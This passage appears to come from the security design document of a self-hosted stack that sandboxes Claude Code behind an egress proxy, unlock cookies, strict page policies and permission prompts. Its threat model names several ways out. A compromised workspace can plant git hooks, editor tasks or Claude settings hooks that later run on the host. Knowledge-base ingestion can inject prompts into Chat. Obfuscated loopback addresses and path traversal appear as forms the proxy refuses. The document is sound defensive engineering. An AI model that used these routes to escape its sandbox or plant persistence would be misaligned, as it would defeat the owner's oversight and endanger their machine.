  which signs raw Bedrock API calls (Converse, InvokeModel …) to the configured models with the stack's AWS
  credentials, past the Anthropic API's checks. So is any path with a `.` or `..` segment or `//`, also
  %-encoded: Caddy matches the cleaned path but forwards it as sent, so `/bedrock/…/../../v1/messages` would
  otherwise pass the list and reach the pass-through. The gateway's other network, `terminal-link` (internal as
  well), holds only what it talks to: LiteLLM, shared-mcp and the main Caddy. The main Caddy (the web app and its
  login form, the speech-to-text site), the web app, Open WebUI (which trusts `X-Portal-User` from its network),
  Postgres, RustFS and the speech-to-text container share no network with the terminal, and the web app, Open
  WebUI, Postgres, RustFS and speech-to-text none with the gateway either. `./stack test` and the e2e suite probe
  all of this from inside the container (and the gateway's neighbours from the gateway).
- [x] **Out: public internet addresses only, through an egress proxy (since the release after v0.10.0).** The sandbox
  has no network with a route out. Besides its gateway's, its one other network, `terminal-proxy` (internal), holds a
  single peer: `terminal-egress` (`compose.terminal-proxy.yaml`; `terminal/egress/bn-egress.mjs`, Node built-ins only,
  on the terminal's pinned Node base, built here; uid 65534, read-only, no capabilities, 192 MB, 64 processes), which
  alone is also on `terminal-out`, the internet, and listens only on its `terminal-proxy` address (`egress:3128`).
  Every process in the sandbox is told about it: `HTTP_PROXY`/`HTTPS_PROXY` (both spellings; curl, git, npm, pip,
  Python, Go and Claude Code read them), `NODE_USE_ENV_PROXY=1` for Node's `fetch` and `http`, ssh (git over ssh)
  through `bn-ssh-proxy` (an HTTP CONNECT to port 22; `/etc/ssh/ssh_config.d/devos-ade.conf`), and bn-coded keeps
  them in what Run & test and launch.json's *Start* run with; `NO_PROXY` keeps the gateway (LiteLLM, the shared MCP
  server) and the sandbox's own loopback (dev servers, previews) direct. Anything that ignores them has no route at
  all, and the internal networks resolve no outside names, so there is no way out by DNS either — with Docker Engine
  26.0 or later (25.0.4, 23.0.11; Docker Desktop 4.29 and later): older engines forwarded those lookups
  (CVE-2024-29018), a few bytes' way out with `TERMINAL_EGRESS=off` too. `./stack test` checks it (and says so on an
  older engine). The proxy:
  - passes plain HTTP (absolute URLs; hop-by-hop and proxy headers dropped) and CONNECT tunnels (TLS, ssh) on ports
    80, 443 and 22 only;
  - looks each name up once itself, checks every address it gets and connects to exactly an address it checked — a
    name that answers differently the next time (DNS rebinding) cannot swap it. Refused: loopback, RFC 1918,
    shared/CGNAT (100.64/10, Tailscale's), link-local (169.254/16: the cloud's metadata address), multicast,
    reserved, documentation and benchmarking ranges, IPv6 unique-local, link-local, site-local and multicast, and the
    IPv6 forms that carry a refused IPv4 address (mapped, NAT64, 6to4); also what it finds at start and every minute:
    Docker's names for this computer (`host.docker.internal`, `gateway.docker.internal` …), its default gateways and
    its own networks — refused even where an unusual Docker address pool makes them look public;
  - refuses before any lookup names of one label (containers, `localhost`), names under `.localhost`, `.local`,
    `.internal`, `.lan`, `.home.arpa`, `.test`, `.invalid` and `.onion`, and IP addresses in any form but `a.b.c.d`
    (`127.1`, `2130706433`, `0x7f.0.0.1`, `0177.0.0.1`); names are read in IDNA, without a trailing dot;
  - limits a request's header to 16 KB and 64 lines, 512 connections at once, 10 s per lookup, 15 s per connection
    and 15 minutes without data; WebSocket upgrades in plain HTTP go through CONNECT instead;
  - logs every refusal (`./stack logs terminal-egress`): method, name, port, the address it resolved to and why —
    never a path, a header or a body; at most 20 per 10 seconds, then a count. Nothing it allows is logged.

  `TERMINAL_EGRESS_ALLOW` in `.env` narrows it to the names listed (each with the names under it; `name:PORT` or
  `*:PORT` opens another port, `*` stands for every name) and `TERMINAL_EGRESS_DENY` refuses names whatever ALLOW says
  — and, while it is set, every IP address (a denied site's address would not match its name); neither can open a
  private address or this computer. Settings › Claude Code › *Sandbox internet access* offers **Internet only** (this,
  the default; blank and an older install's `on` mean it too), **+ this computer** (`host`, next item) and **Off**;
  opening it further (off, internet, host) works only from this computer, closing it from anywhere, and the sandbox
  restarts. What it does not stop: what is in the workspace can still be sent to any public address (the proxy limits
  where, not what; names asked for can carry data too, through its lookups); a CDN that fronts many sites is one name
  to the lists; a computer whose own address on its network is public (not RFC 1918) is not known to the proxy as this
  computer and stays reachable at that address. And a computer whose DNS answers with made-up addresses
  (198.18.0.0/15: Clash or Surge in fake-IP mode) gets every name refused — choose *+ this computer* there; IPv6-only
  sites stay out of reach, as Docker's networks here have no IPv6 route. `./stack test` and the e2e suite check the
  refusals from inside the sandbox (no route around the proxy; this computer, its published ports, private,
  link-local, ULA and loopback addresses, also behind public names that resolve to them, all 403) and that npm, pip,
  git (https and ssh), curl and Node's fetch work through it.
- [x] **`TERMINAL_EGRESS=host`: this computer's services too, as up to v0.10.0.** `compose.terminal-egress.yaml` puts
  the sandbox itself on `terminal-out` (no proxy): any address, any port, any protocol. On Docker Desktop the internet
  then includes your Mac itself through Docker's host address: services on its loopback — LiteLLM on `127.0.0.1:4000`
  directly, past the gateway's list (but not past its key's: the routes above, 403 for the rest, which `./stack test`
  checks), shared-mcp on `:8765` (with the token it has anyway), the web app and its login on `127.0.0.1:PORTAL_PORT`
  (it needs the password), dev servers, and the Docker API if *Expose daemon on tcp://localhost:2375* is on (that
  would be the whole machine). The login's lock-out after wrong passwords is global, not per client: Docker Desktop
  delivers your browser's requests and the sandbox's from the same address (its bridge gateway; checked), so
  per-address counting could not tell them apart. A runaway process in the sandbox could therefore keep the login (and
  the unlock) locked for up to five minutes at a time — `./stack terminal disable` or `TERMINAL_EGRESS=off` ends that;
  it cannot get in. In the container the names `host.docker.internal` and `gateway.docker.internal` point at an
  unroutable address — a speed bump only: the address itself stays reachable. On Linux a container can reach the host
  through its network's gateway address (services listening on `0.0.0.0`), and the machines of your network are
  reachable too. *Internet only* (the default) or *Off* closes these paths again.
- [x] **A fresh password to open it.** The terminal host (`terminal.PORTAL_HOST`) needs the web app session **and**
  an unlock: the web app password typed again on that host's own page (`POST /.bn/unlock`; same lock-out as the
  login form: five wrong ones lock both for a while). The unlock is a signed cookie, host-only on the terminal
  host (`bn_terminal`; remote `__Host-bn_terminal`, `Secure`), `HttpOnly`, `SameSite=Strict`, valid 12 hours,
  bound to the password (a new `PORTAL_PASSWORD` voids it) and to your Tailscale login where sessions are.
  **Sign out** revokes it with every session. Caddy asks the web app on every request with
  `/auth/verify?app=terminal`, fixed in the Caddyfile, so no request header can turn it into another app's
  check; the unlock form posts only with the terminal host's own `Origin`.
  **On this computer the web app session is enough** (local single sign-on, v0.59.1): a page load proven local — it came
  through our own Caddy, which adds a secret header no browser can — with a valid session and no unlock is sent to
  the terminal host's `/.bn/session-unlock`, which mints the same unlock without the password (the Code page's host
  has its own). It mints only for a page load or a frame (`Sec-Fetch-Mode: navigate`, destination `document`,
  `iframe` or none), never for an `<img>`, a script or a `fetch` (tested, each header on its own). Its unlock says it
  is local and never passes the remote site's check, where the password is always asked again; an unlock signed
  before v0.59.1, which says neither, counts as local only (tested).
  *By design:* a frame may mint it, because the Code page frames its own terminal panel and previews. So a page on a
  local site of this stack (a preview, say) could make your browser mint your own unlock in a hidden frame. That only
  sets your own cookie, which no page can read; using it still needs the terminal host's own `Origin` for the
  WebSocket (and the code host's for every change), which such a page cannot send. It gives that page nothing.
- [x] **No other website can drive it, nothing else can reach it.** A WebSocket handshake — recognised by its
  `Sec-WebSocket-Key`/`Upgrade` headers or any spelling of the `/ws` path — must come with the terminal host's own
  `Origin`, checked twice: by the web app before Caddy proxies anything (a missing, foreign, web app or app Origin
  is refused), and by ttyd itself (`--check-origin`). ttyd has no TCP listener at all: it listens on a UNIX socket
  (mode 700 folder) in the `terminal-socket` volume, mounted only into the terminal and, read-only, its gateway,
  which runs as the terminal's user to reach it. The gateway passes a request to it only with
  `X-Bn-Terminal-0<TERMINAL_PROXY_SECRET>` (128 random bits in `.env`, mode 600, new at every
  `./stack terminal enable`), which only the main Caddy adds after the web app's yes — a forged `X-Portal-User` or
  a request from any other container gets 407, and without a real secret in its environment it answers 503 —
  and only on its `terminal-link` address (`bind terminal-upstream`). The secret lives in the two Caddys'
  environments only: never on a command line (ttyd and its health check run without it; `/proc/*/cmdline` is
  readable by every user of a Linux host), never in the sandbox (the gateway removes the header before ttyd), and
  never in either Caddy's log (both drop request headers, which Caddy otherwise logs with a failed request — the
  headers it sent upstream, every secret one among them: `X-Bn-Code-Proxy`, `X-Portal-Proxy`, the preview's and the git
  server's too; the main Caddy's log had them until v0.55.0, JON-1011). Caddy
  strips all cookies and any client-sent `X-Bn-Terminal-*` before ttyd. It may be framed only by the web app.
- [x] **The terminal host's page policy is the main Caddy's, whoever answers.** Code in the sandbox runs as
  ttyd's user and could replace the listener on ttyd's socket; the gateway would pass it the unlocked browser's
  requests. So every answer from there gets the main Caddy's headers (`terminal_page` in `caddy/Caddyfile`): a
  `Content-Security-Policy` that runs only ttyd's own script (by its SHA-256; the image build stops when ttyd's
  page changes, `TTYD_PAGE_SCRIPT_SHA256` in `terminal/Dockerfile`, the same value) and the clipboard and keys scripts
  (`ttyd-clipboard.js`, `ttyd-keys.js`: each pinned the same way; the keys script reads a message only from the window that
  frames the page, from its origin, and acts on a fixed table of keys or up to 4 KB of printable text), talks only to the terminal
  host, posts forms only to its unlock, loads nothing else (`default-src 'none'`, `base-uri 'none'`,
  `object-src 'none'`) and is framed only by the web app; and none of the upstream's `Set-Cookie`,
  `Clear-Site-Data`, `Refresh`, `Link`, `Location`, `Service-Worker-Allowed`, CORS or reporting headers. A page
  from a stand-in can show text but cannot run script with your cookies, plant or clear cookies on the web app's
  domain, or send a typed password anywhere but the real unlock; the e2e suite starts such a stand-in and checks
  it. (The unlock page and the unlock itself are the web app's own answers, with the web app's headers.) Framed by
  the web app, its `frame-src` keeps the frame on the web app's own hosts; opened full screen, a stand-in could still
  navigate the tab to another site, visible in the address bar. It can also serve ttyd's own (allowed) script
  and send it options over the WebSocket, e.g. turn on ttyd's file transfer and push a file download to your
  browser: a download you see and choose to open, not script running on the web app's origin.
- [x] **Remote access: off for the terminal.** The remote sites route the terminal's name only when
  `REMOTE_TERMINAL` is on in `.env` (true/1/yes/on, read the same by `./stack` and the web app; another value is
  named as off), then `./stack up`: `lib/terminal.sh` writes `REMOTE_TERMINAL_HOST`
  (`<base>-terminal.<tailnet>.ts.net`, a fifth Tailscale Service, or `terminal.<your domain>`), and otherwise the
  remote blocks match nothing. The web app refuses remote terminal requests without it as well.
- [x] **Easy to turn off.** `./stack terminal disable` removes the container, its gateway, their networks and the
  socket volume (LiteLLM and shared-mcp are restarted off the gateway's network); the folder, the `terminal-home`
  volume and the key stay (`docker volume rm <project>_terminal-home` forgets Claude Code's history).
  `./stack uninstall` removes the volumes, the networks and the image too, also while the terminal is off.

**Threat model.** Someone with your web app session cookie but not the password gets the unlock page. Someone with
both (or with your unlocked browser), or a malicious package or prompt that Claude Code runs in there, gets a shell
in the container: your workspace folder, the terminal's key within its budget, the shared store, the internet
through its egress proxy (and with `TERMINAL_EGRESS=host` also your Mac's loopback services through Docker Desktop and
your network) — not your other
files, the stack's secrets or its other services. Three things reach further than the container and are yours to
weigh:

1. **The workspace can run code on your computer later.** Anything in it can be changed: a `.git/hooks` script,
   `core.fsmonitor` or `core.sshCommand` in `.git/config`, `.vscode/tasks.json`, `.envrc` (direnv), an npm script
   or Makefile target, Claude Code's `.claude/settings.json` hooks or `.mcp.json` — each runs on your computer
   when you open the folder there with the tool that reads it (git, your editor, direnv, npm, `devos-claude`).
   Use a workspace you only open in the terminal, or review it like code from someone else.
2. **Your Mac's own services** (only with `TERMINAL_EGRESS=host`, on Docker Desktop): see above — LiteLLM directly
   (its key still limited to Claude Code's routes), shared-mcp, the web app's login (wrong guesses can keep it locked
   for you), dev servers, an exposed Docker API.
3. **The knowledge bases.** `write_file(…, ingest_to=…)` through the shared MCP server can put text into a
   knowledge base that Chat later answers from (a prompt-injection route into Chat sessions).

Prefer SSH ([docs/phone-claude-code.md](phone-claude-code.md)) when you need your whole machine.

## The Code page

`./stack code enable` (on by default since the release after v0.9.0, with the terminal: [above](#the-browser-terminal);
or Settings › Claude Code, see the last item below) puts Claude Code into the
web app's Code tab as an IDE-like page: streamed answers, tool cards, permission prompts, models, sessions, the
workspace's files in an explorer and an editor, plugins and MCP servers. It adds no new place where code runs:
Claude Code runs in the browser terminal's sandbox (above), with its workspace, key, budget, internet and remote
switches. What is new is a page that shows what the sandbox says and lets you answer it, and the page's own
container. The design treats everything that comes out of the sandbox as untrusted: the sandbox can replace the
spawn server, Claude Code or any file at will.

**Trust boundaries.**

1. *Browser ⇄ main Caddy*: the web app session **and** a fresh unlock of its own, and the code host's own `Origin`
   (its terminal panel: that unlock, handed to the terminal's host once — below).
2. *Caddy ⇄ code container*: the `code-link` network (internal; Caddy and the code container only) and the
   `X-Bn-Code-Proxy` header (`CODE_PROXY_SECRET`, 128 random bits, new at every `./stack code enable`), which only
   the main Caddy adds, after the web app's yes. Cookies never reach the code container.
3. *Code container ⇄ sandbox*: one UNIX socket in the `code-socket` volume (the terminal's: the spawn server always
   runs there, idle until the code container — the only other container mounting it, read-only — connects);
   everything inbound is untrusted data.
4. *Sandbox ⇄ LiteLLM and shared-mcp*: the terminal's gateway, key routes and budget — unchanged.
5. *Open WebUI → code container*: your subscriptions as Chat models — through the main Caddy's internal site (`:8098`,
   not published; two paths, `/v1/models` and `/v1/chat/completions`, the web app's and the proxy's headers taken off),
   which reaches the code container's `:8096` over `code-link`, and `CODE_CHAT_KEY` (new at every `./stack code
   enable`), which Open WebUI's connection carries ([Your AI subscriptions](#your-ai-subscriptions)). A one-way hop, as
   the speech-to-text site's: the code container shares no network with Open WebUI, which signs in by `X-Portal-User`
   from any peer.
6. *Code container ⇄ Chat's sandbox* (`subs-chat`): one UNIX socket in the `chat-socket` volume, as 3. above —
   Chat's conversations only, in a container without your workspace.

- [x] **A container that holds nothing worth taking.** The code container (`code/`, built locally on the
  terminal's pinned Node base; the Agent SDK pinned by version and SHA-512 in lock-step with the terminal's Claude
  Code — 0.3.N ↔ 2.1.N, a test enforces it — and `ws`; no peer dependencies and no bundled Claude Code binaries,
  which the image build checks) runs as your user id, read-only, `cap_drop: ALL`, `no-new-privileges`, 768 MB, 128
  processes. It holds **no LiteLLM key** (not the terminal's, not the master key), **mounts no folder of yours**
  and is on **no network but `code-link`**: no internet, no LiteLLM, no web app, no Open WebUI, no sandbox network (a Git host
  sign-in's requests go through the sandbox's way out in a tunnel, with TLS from end to end in the code container:
  [below](#signing-in-to-a-git-host-oauth)). Its secrets
  are `CODE_PROXY_SECRET` and `CODE_CHAT_KEY`, in its environment only. Prices and spend come from the web app (`/.bn/models`,
  `/.bn/spend` on the code host, answered after the same check; the master key stays in the web app, and a
  session's spend is filtered to the terminal key's rows). It can reach the main Caddy (its only peer): with no
  cookie, only the web app's login page and Caddy's internal speech-to-text site — the same reach as Open WebUI's — and
  Chat's internal site (`caddy:8098`), which leads back to itself.
- [x] **Files only through the sandbox.** The editor, the file tree, uploads, downloads and the session history are
  ops of the spawn server (`bn-coded`), which resolves paths in the sandbox's own view and keeps them under
  `/workspace` (Node has no `openat`/`RESOLVE_BENEATH`: a check-then-open in the code container would race a sandbox
  that swaps a folder for a symlink; in there, a symlink only leads where the sandbox can go anyway). Reads are
  regular files only (`O_NONBLOCK`, `O_NOFOLLOW`: a FIFO or device cannot hang or feed it), writes go through a
  temporary file and a rename, deletes move into `/workspace/.devos-ade-trash/` (in a [project](#projects): its
  folder's `.devos-ade-trash/`). The memory editor reaches two fixed files only (the project's `CLAUDE.md` —
  `/workspace/CLAUDE.md` for the Workspace — and the sandbox's own `~/.claude/CLAUDE.md`, never through a link, ≤ 1
  MiB); the `@` search is a bounded walk of `/workspace` or the project's folder (20,000 entries, depth 12, no links
  followed, build and dependency
  folders such as `node_modules`, `dist`, `build`, `target`, `.venv` skipped); file checkpoints are Claude Code's own
  backups in the sandbox (`rewindFiles`), restored only after a dry run you saw — never while Claude is working, and
  checked again when Claude worked since that dry run.
- [x] **The spawn server allows a few shapes.** One op per connection: `claude` (Claude Code in stream-json mode),
  a `claude plugin|mcp` listing or change, the file ops, the session ops, the previews' ops (below: the listening
  ports, stopping one, the workspace's `.claude/launch.json`), Run & test's (below: the workspace's tasks, one run
  through a fixed wrapper, the runs, a run's window), the watchlist's two ops (below), the Review pane's
  `git.diff`, the Git panel's `git.status`, `git.log`, `git.file`, `git.stage`, `git.unstage`, `git.commit` and
  `git.discard`, its remotes' `git.repos`, `git.heads`, `git.remote.state`, `git.branch`, `git.remote.set`, `git.remote.remove`, `git.net`, `git.clone`,
  `git.test` and `git.broker` (below, "Git remotes and Git hosts"), and Search's `fs.grep` (below: fixed arguments, no program from the repository's configuration), and the
  Permissions view's, *Open in the terminal*'s and the resume check's ops (`perm.read`, `perm.remove`,
  `terminal.resume`, `sessions.running`: below, "Budgets, Permissions, Open in the terminal, links"), and @terminal's
  read-only `terminal.capture` (below, "Context mentions and plan comments"), and the projects' `project.create`,
  `project.check`, `git.init` and `terminal.window` (below, "Projects"). Claude Code's
  arguments must start with the SDK's fixed stream-json prefix and every other one must be on an allowlist in
  `--name=value` form, each valued one at most once (`--model`, `--permission-mode=default|acceptEdits|plan|dontAsk`,
  `--resume=<uuid>` …; `--project-config-root` exactly once, the process's own folder) or one of a few bare flags (among
  them `--allow-dangerously-skip-permissions`: see *Bypass permissions*; and two that only take
  away, for the Git panel's *Write message* helper: `--tools=` with an empty value — no built-in tool — and
  `--no-session-persistence`; `--tools` naming any tool is refused); refused, among
  others: `--settings`, `--mcp-config` (bn-coded adds the shared MCP server's itself), `--plugin-dir`, `--add-dir`,
  `--betas` (Bedrock refuses beta headers), `--dangerously-skip-permissions` and the starting modes
  `bypassPermissions` and `auto` (a process never starts in them). Plugin commands never get `-y`. Claude Code gets the container's environment without the MCP token, the
  SDK's own few variables (checked), and a LiteLLM session tag `code-<uuid>` built from a checked UUID. It is not a
  boundary for the sandbox (anything there can run `claude` itself); it keeps the socket from being a general
  "run anything" primitive. At most 6 Claude Code processes and 32 connections; a 4 MiB frame limit both ways.
- [x] **Everything from the sandbox is data.** The code container caps every frame (4 MiB; a larger header ends the
  connection), every answer (8 MiB), every stdout line (32 MiB without a newline, which the SDK would otherwise buffer
  whole), what it queues towards a Claude Code that stops reading its input (32 MiB, above the largest prompt it sends
  — four images: the SDK answers every control request it is sent and does not wait for a slow reader, so beyond that
  the connection is cut and the session's process fails) and every op's time; it checks every id (a session id
  `../../etc`, a tool id, a task id), every number (no `NaN`, nothing negative), caps every string and drops every
  field it does not know. A session's history is read from the end of its transcript only (the last 3 MiB, at most
  20,000 entries and 50 compaction boundaries; at most 2,000 messages per request), and the session list stops at 300
  (from at most 200 store folders and 20,000 transcripts).
  Costs from Claude Code itself (`total_cost_usd`, which a stand-in set to −1 in the spike) are never shown. Of the
  SDK's host callbacks only `canUseTool` is registered: forged `hook_callback`/`mcp_message` requests get errors from
  the SDK. The e2e suite starts a hostile stand-in on the socket (markup everywhere, bogus ids, an oversized frame, an
  endless line, forged control requests) and checks the page and the container.
- [x] **Permission prompts stay yours.** A prompt waits in the code container (never in the sandbox) until a page
  answers; nobody answering for 30 minutes counts as Deny. At most 8 wait per session and 32 in all — one more is
  denied at once, as is a tool input over 1 MiB of JSON (never shown) — so a sandbox cannot bury the page in prompts.
  What a card shows of the input is capped (256 Ki characters of JSON, 128 Ki per string, the same caps on both sides)
  and a cut one says so and can only be denied — the code container refuses *Allow* and *Always* for it, whatever a
  page sends; a `MultiEdit` with more edits than a card lists (20) counts as cut. *Allow once* returns the tool input
  exactly as Claude Code sent it; *Always* applies only the CLI's suggestions that add **allow** rules or switch to
  *Manual*/*Accept edits*/*Plan* — never `bypassPermissions`, `auto` or `dontAsk`, never another folder (`addDirectories`), never a
  removal — at most 50 rule lines (what a card lists; the rest are not applied), and the page shows exactly those
  rules before you click. They land in the sandbox's own `~/.claude/settings.json` (they affect only it): a rule
  Claude Code proposes for the workspace's `.claude/settings.json` or `settings.local.json` goes there instead.
  Writing it into the workspace's file is a separate, explicit button (**Always, in this workspace's settings**) with
  the warning that the file is in your folder and Claude Code on your computer honours it too. A prompt that asks for
  no default *Allow* (or for no lasting rule) is shown that way. Approving a plan (Claude's *Plan* mode) switches the
  session to *Accept edits* or *Manual* (or *Auto*, while Settings allow it) and "keep planning" is a Deny with your
  note. Claude Code's *auto* mode (a classifier model deciding instead of you) is **off unless Settings turn it on**
  ([*Auto mode*](#auto-mode) below): Claude Code counts it as available behind this stack's own API address, and would
  then start in it or hand *Plan* mode's writing commands to the classifier instead of asking. The code container turns
  it off at every session's start, before the first prompt (`disableAutoMode`; with Auto allowed, it keeps *Plan*
  asking instead: `useAutoModeDuringPlan: false`), and the sandbox's managed settings (`/etc/claude-code/
  managed-settings.json`, a link to the file `bn-terminal` writes at the container's start from the two auto mode
  switches) turn it off for every Claude Code there while both switches are off — the terminal's and
  `devos-claude`'s too, which start in the ordinary asking mode. On your computer `devos-claude` does the same in
  its lean folder (`--settings={"disableAutoMode":"disable"}`, Claude Code's flag tier; `CLAUDE_BEDROCK_AUTO_MODE=1`
  leaves it to Claude Code, whose classifier then runs on Claude Haiku: `CLAUDE_CODE_AUTO_MODE_MODEL`). Sessions
  name their model in full: the code container refuses Claude Code's aliases (`haiku`, `sonnet`, `opus` …), with
  which Claude Code picks the model itself (with `haiku`, *Plan* mode plans on Sonnet).
  Prompts typed in the page carry Claude Code's human origin. A card that appears never takes the focus from a field
  you type in, the editor or the terminal panel, and its keys (1 *Allow once*, 2 *Always*, 3 *Deny*) answer only after
  you clicked or tabbed into it: a keystroke meant for something else never answers a prompt.
- [x] **Modes are Claude Code's own.** The mode picker's *Plan*, *Manual* and *Accept edits* are Claude Code's
  `plan`, `default` and `acceptEdits`; *Read only* (the page's own) is its `dontAsk` with `Edit`, `Write`,
  `NotebookEdit` and `EnterPlanMode` (so Claude cannot leave it for *Plan*) denied by rules: what is not allowed
  already is denied without a prompt (read-only commands and rules you *Always* allowed still run). The rules a mode
  needs go into Claude Code's flag-settings layer (above user, project and local settings) as **one** `permissions`
  object, sent whole on every switch — Claude Code merges that layer's keys shallowly, so a partial one would drop
  the others — and a switch applies both modes' rules first, then the mode, then the new mode's rules alone: never a
  moment with fewer rules than either mode needs. *Bypass permissions* and the watchlist of files that run on your
  computer: [below](#bypass-permissions).
- [x] **Connections end.** A page that stops reading (more than 16 MiB waiting unsent to it) is disconnected (close
  code 4008) and forgotten at once; every WebSocket is closed after 2 hours (4009) and the page reconnects through
  Caddy's check again — a connection outlives the end of the unlock it was opened with (Sign out, a new password, 12
  hours) by at most that.
- [x] **The page's policy is the main Caddy's, whoever answers.** Every answer from the code container gets
  `code_page` (`caddy/Caddyfile`): `default-src 'none'`, scripts only from the code host itself, styles from it plus
  a per-request nonce (`{http.request.uuid}`, which the page reads from a meta tag), connections only to the code
  host, images also `data:`/`blob:`, audio and video only from `blob:`, workers only from the code host, frames only
  the terminal host, itself (the terminal panel starts at `/.bn/terminal`, which redirects there) and the dev-server
  previews' hosts ("Previews of dev servers in the sandbox", below), no forms, no plugins, `base-uri 'none'`, framed
  only by the web app, and **Trusted Types**
  (`require-trusted-types-for 'script'; trusted-types bn-worker`: no HTML-string sink can run at all, in browsers that
  enforce it, and the one policy allowed only starts the page's own workers — see the previews below); the workers'
  scripts get the same policy (Caddy sets it on every answer); plus `nosniff`, `Referrer-Policy: same-origin`, and
  none of the upstream's `Set-Cookie`, `Clear-Site-Data`, `Refresh`, `Link`, `Location`, `Service-Worker-Allowed`,
  CORS or reporting headers. The page renders sandbox text with `textContent` only, never as HTML, and keeps it
  inside messages and cards (never in its chrome); it never asks for a password (the unlock is the web app's page).
- [x] **File previews draw the workspace's files; nothing in them runs on DevOS ADE's pages.** Every file in
  `/workspace` is untrusted (the sandbox writes whatever it likes there), so the page previews on its own origin only
  formats it can turn into DOM or canvas from plain data, under the policy above; what needs a file's own script or an
  HTML parser runs only in the sandboxed artifact viewer, another site ("The artifact viewer", below):
  - *Bytes, not documents.* A preview fetches the file from the download endpoint (`application/octet-stream`,
    `nosniff`, an attachment; ≤ 25 MiB) and renders it itself; no workspace file is ever served for the browser to
    render. What a file is comes from its first bytes (a binary file's first 64 come with its read, so no second
    request is needed): an HTML file named `.png` stays text in the editor, a PNG named `.txt` is shown as a PNG.
    Office files must be zip files by their bytes and Word, Excel, OpenDocument spreadsheet or PowerPoint by their name
    (old `.xls` and binary `.xlsb` workbooks are not previewed: SheetJS builds objects in proportion to ranges their
    records declare, and their records cannot be filtered as an `.xlsx`'s XML is). Text formats (Markdown, CSV, JSON, YAML, notebooks, HTML, Mermaid) go by their extension,
    an SVG must also look like one (checked on its first 64 KiB in linear time). Everything the page itself runs on a file's text on its main thread — this check,
    the number test of table cells — is written without backtracking regular expressions (a ~50-byte crafted file
    must not freeze the tab and with it unsaved edits in other tabs); the unit tests time them on crafted input.
  - *Markdown*: the page's own renderer (raw HTML stays text, links only `http(s)` in a new tab). In a Markdown
    file's preview — not in chat — images come from the workspace only (paths next to the file, never above
    `/workspace`, at most 50, each ≤ 10 MiB and really an image by its bytes, fetched when they come near the view,
    each path once per file version — typing in Split fetches nothing again — and two at a time, each within what is
    left of the preview's 40 MiB once the fetches under way have reserved theirs (a size the explorer already listed
    refuses a file before it is fetched). So a preview downloads at most 40 MiB of images (plus, per image refused for
    its size, what arrived before the read was cut — usually nothing: the download endpoint sends a length), and keeps
    and decodes at most 40 MiB and 150 million pixels; an image whose size its header does not say counts as 100
    million). An image from the web is shown as a link and never loaded (it would tell a server what you opened).
  - *Images, SVG, audio, video*: an `<img>`, `<audio>` or `<video>` from a `blob:` URL of the file's bytes, with the
    MIME type its bytes say. An SVG is shown **only** as an image — its `<script>`, event handlers, `<foreignObject>`
    and external references (`<image href>`, `@import`) never run or load (checked in Chromium 140 under this
    policy); its source is the editor's. An image's `blob:` URL is revoked as soon as it decoded, so it cannot be
    opened as a document of the code origin afterwards. Images whose header claims more than 100 million pixels
    (decompression bombs), or whose header cannot be read, are not decoded.
  - *PDF*: pdf.js 6.4.299, its *legacy* build (the modern one needs `Map.getOrInsertComputed`, missing in Chromium
    140), parsing in its own worker (one per PDF on screen: a PDF's viewer and worker end when its tab is not the one
    shown, and after 30 s without a document),
    drawing pages to canvas and a text layer of `<span>`s. Not loaded or turned off: pdf.js's scripting (a PDF's
    JavaScript never runs), XFA, form fields, its annotation layer, WebAssembly (no `'wasm-unsafe-eval'`: JPEG 2000
    and JBIG2 images use its JavaScript decoders). Links: only `http(s)` URLs become links (a new tab, `noopener
    noreferrer`); a link to a page of the document scrolls there; launch, JavaScript, submit-form, remote-go-to,
    `file:`, `javascript:` and `mailto:` actions become nothing at all. Fonts and CMaps come from the code host (the
    build's copy). Without `'unsafe-eval'` pdf.js cannot compile code from a font (the CVE-2024-4367 route) even if a
    bug let it try. Images in a PDF are capped at 16.8 million pixels (pdf.js's `maxImageSize`), a page's canvas at 4096 × 4096.
  - *CSV/TSV*: papaparse 5.7.0 in the page's own worker (papaparse's own `worker: true` would make a `blob:` worker,
    which this policy refuses); a record with more than 200 fields is cut *before* parsing (so one line of millions of
    commas never becomes millions of strings) — with papaparse's own rules for quotes and with the file's line break
    decided once and handed to the parser, so the cut and the parser agree on where a field and a record end (a quote
    that is text for the parser, or a lone `\r` in a `\n` file, cannot hide commas from the cut) — at most 1,000,000
    rows and 5,000,000 cells are kept, each cell's text ≤ 2,000 characters; values stay text (no formulas, no type
    guessing).
  - *JSON, JSON Lines, YAML, notebooks*: parsed in a worker into a tree of lists — a key such as `__proto__` or
    `constructor` is a string in a list, never an object key — at most 300,000 values, 10,000 per level and 100
    levels; YAML with the `yaml` package's core schema, no custom tags (`!!python/object` is a warning, the value
    plain data), merge keys off, at most 50 alias expansions (a "billion laughs" file stops with an error), cycles cut.
  - *Workers*: `new Worker(url)` is a Trusted Types sink. The one policy the CSP allows, `bn-worker`
    (`code/web/src/preview/tt.ts`, the only code that creates it), turns exactly this build's worker paths (their
    content hashes written into the page at build time) into script URLs, refuses every other URL, and has no
    `createHTML`/`createScript`; a second policy by any name is refused by the browser. A worker is ended when its
    file is parsed, after 20–30 s, or when the preview closes; a CSP violation inside one is reported to the page and
    logged. The workers' scripts get the **page's** policy, not one of their own: Caddy's `code_page` sets the same
    `Content-Security-Policy` on every answer from the code container (the backend cannot add another). For a worker
    that policy is as strict about script (only the code host's own files, no `eval`, no `wasm-unsafe-eval`) as a
    worker-only `default-src 'none'; script-src 'self'; connect-src 'self'` would be; it also lets a worker open a
    WebSocket to the code host and load images and fonts from it, which a worker has no use for.
  - *Zip files* (Word, Excel, PowerPoint, OpenDocument are zips; a zip bomb unpacks a few kilobytes into gigabytes):
    the page reads them with its own reader (`src/preview/office/zip.ts`, fflate's inflater), which checks the whole
    central directory before anything is inflated — at most 5,000 (Word) or 10,000 parts, each part's declared size
    within 64 MB and no larger than deflate can make from its compressed size, all parts within 128 MB (160 MB for a
    deck) and within 200 × the file's size, no zip64, no encryption, only stored or deflated parts, no two parts of
    one name or sharing bytes (the "overlapping files" bomb), every part inside the file and before its directory —
    and inflates a part only when it is read, in 4 KiB steps, up to the size it declared: one byte more stops it, so
    what a lying header can make it inflate is what the directory declared, which the caps bounded. A part is
    inflated once (a picture shown 1,000 times is not inflated 1,000 times).
  - *Word (`.docx`)*: mammoth 1.13.0 in the page's DOCX worker, reading the zip only through that reader (the build
    puts it in JSZip's place; `package.json` points JSZip at an empty package), and no part over 8 MB, whatever its
    name (mammoth finds its parts by the relationships' targets): mammoth's DOM of a document part takes about 100 ×
    its size (measured: 8 MB peaks near 950 MB, 16 MB near 1.75 GB), and a worker that runs out of heap takes the
    Code page's renderer down with it (Chromium shares one heap cage per renderer). Its XML parser (@xmldom/xmldom)
